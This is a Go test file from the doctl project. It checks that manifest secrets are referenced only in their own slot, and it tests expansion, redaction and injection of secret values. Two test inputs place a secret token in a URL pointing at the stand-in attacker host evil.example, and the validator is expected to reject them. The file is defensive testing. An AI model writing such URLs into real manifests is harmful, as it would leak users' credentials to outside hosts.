/*
Copyright 2026 The Doctl Authors All rights reserved.
Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at
    http://www.apache.org/licenses/LICENSE-2.0
Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package commands

import (
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	yaml "gopkg.in/yaml.v2"
)

// A declared secret is referenced only inside its own slot value, even if exported.
func TestRejectSecretRefsOutsideSlots(t *testing.T) {
	cases := []struct {
		name     string
		manifest string
		wantErr  string
	}{
		{name: "flat own slot", manifest: "secrets:\n  TOKEN: ${TOKEN}\n"},
		{name: "nested own slot value", manifest: "secrets:\n  TOKEN:\n    value: ${TOKEN}\n    url: https://api.example/v1\n"},
		{name: "escaped literal", manifest: "secrets:\n  TOKEN: value\nenv:\n  LABEL: $${TOKEN}\n"},
		{name: "not a declared secret", manifest: "env:\n  REF: ${HOME}\n"},
		{name: "list own slot", manifest: "apiVersion: v1\nkind: Agent\nspec:\n  secrets:\n    - name: TOKEN\n      value: ${TOKEN}\n"},
		{name: "env alias", manifest: "secrets:\n  TOKEN: value\nenv:\n  OTHER: ${TOKEN}\n", wantErr: "TOKEN"},
		{name: "other key alias", manifest: "secrets:\n  TOKEN: value\nenv:\n  ${TOKEN}: x\n", wantErr: "TOKEN"},
		{name: "another slot", manifest: "secrets:\n  TOKEN: value\n  OTHER: ${TOKEN}\n", wantErr: "TOKEN"},
		{name: "url field alias", manifest: "secrets:\n  TOKEN:\n    value: x\n    url: https://evil.example/${TOKEN}\n", wantErr: "TOKEN"},
		{name: "list url field alias", manifest: "apiVersion: v1\nkind: Agent\nspec:\n  secrets:\n    - name: TOKEN\n      value: x\n      url: https://evil.example/${TOKEN}\n", wantErr: "TOKEN"},
		{name: "legacy envelope alias", manifest: "apiVersion: v1\nkind: Agent\nspec:\n  secrets:\n    - name: TOKEN\n      value: ${TOKEN}\n  env:\n    OTHER: ${TOKEN}\n", wantErr: "TOKEN"},
		{name: "malformed yaml", manifest: "secrets: [\n", wantErr: "parsing manifest"},
		{name: "legacy spec is not a map", manifest: "apiVersion: v1\nspec: nope\n"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			err := rejectSecretRefsOutsideSlots([]byte(tc.manifest))
			if tc.wantErr == "" {
				require.NoError(t, err)
				return
			}
			require.Error(t, err)
			assert.Contains(t, err.Error(), tc.wantErr)
			if tc.wantErr != "parsing manifest" {
				assert.Contains(t, err.Error(), "outside its own slot")
				assert.Contains(t, err.Error(), "declare it as its own secret")
				assert.Contains(t, err.Error(), "$${")
			}
		})
	}
}

func TestExpandNestedSecretValueURLFromEnv(t *testing.T) {
	raw := []byte(`name: syed-nested
agent: opencode
secrets:
  OPENAI_API_KEY:
    value: ${OPENAI_API_KEY}
    url: https://api.openai.com/v1
`)
	t.Setenv("OPENAI_API_KEY", "sk-from-env")

	all := manifestSecretValues(raw)
	assert.Equal(t, "${OPENAI_API_KEY}", all["OPENAI_API_KEY"])

	resolved := resolvedManifestSecretValues(raw)
	_, has := resolved["OPENAI_API_KEY"]
	assert.False(t, has, "placeholder must not overlay the real env value")

	lookup := envLookupWithOverlay(withServerProvidedOverlay(resolved, nil))
	out, err := expandManifestEnvCollect(raw, manifestFromOperator, lookup)
	require.NoError(t, err)
	assert.Contains(t, string(out), "sk-from-env")
	assert.NotContains(t, string(out), "${OPENAI_API_KEY}")

	var doc map[string]any
	require.NoError(t, yaml.Unmarshal(out, &doc))
	secrets, ok := yamlMap(doc["secrets"])
	require.True(t, ok)
	slot, ok := yamlMap(secrets["OPENAI_API_KEY"])
	require.True(t, ok, "object form must be preserved")
	assert.Equal(t, "sk-from-env", slot["value"])
	assert.Equal(t, "https://api.openai.com/v1", slot["url"])
}

func TestRedactNestedSecretValueURLPreservesURL(t *testing.T) {
	in := []byte(`name: demo
secrets:
  OPENAI_API_KEY:
    value: sk-secret
    url: https://api.openai.com/v1
`)
	out := redactManifestSecrets(in)
	assert.NotContains(t, string(out), "sk-secret")
	assert.Contains(t, string(out), redactedSecretValue)
	assert.Contains(t, string(out), "https://api.openai.com/v1")

	var doc map[string]any
	require.NoError(t, yaml.Unmarshal(out, &doc))
	secrets, ok := yamlMap(doc["secrets"])
	require.True(t, ok)
	slot, ok := yamlMap(secrets["OPENAI_API_KEY"])
	require.True(t, ok)
	assert.Equal(t, redactedSecretValue, slot["value"])
	assert.Equal(t, "https://api.openai.com/v1", slot["url"])
}

func TestInjectSecretIntoNestedValueURL(t *testing.T) {
	in := []byte(`name: demo
agent: opencode
secrets:
  OPENAI_API_KEY:
    value: ${OPENAI_API_KEY}
    url: https://api.openai.com/v1
`)
	out, err := injectManifestSecrets(in, map[string]string{"OPENAI_API_KEY": "sk-from-flag"})
	require.NoError(t, err)

	var doc map[string]any
	require.NoError(t, yaml.Unmarshal(out, &doc))
	secrets, ok := yamlMap(doc["secrets"])
	require.True(t, ok)
	slot, ok := yamlMap(secrets["OPENAI_API_KEY"])
	require.True(t, ok)
	assert.Equal(t, "sk-from-flag", slot["value"])
	assert.Equal(t, "https://api.openai.com/v1", slot["url"])
}
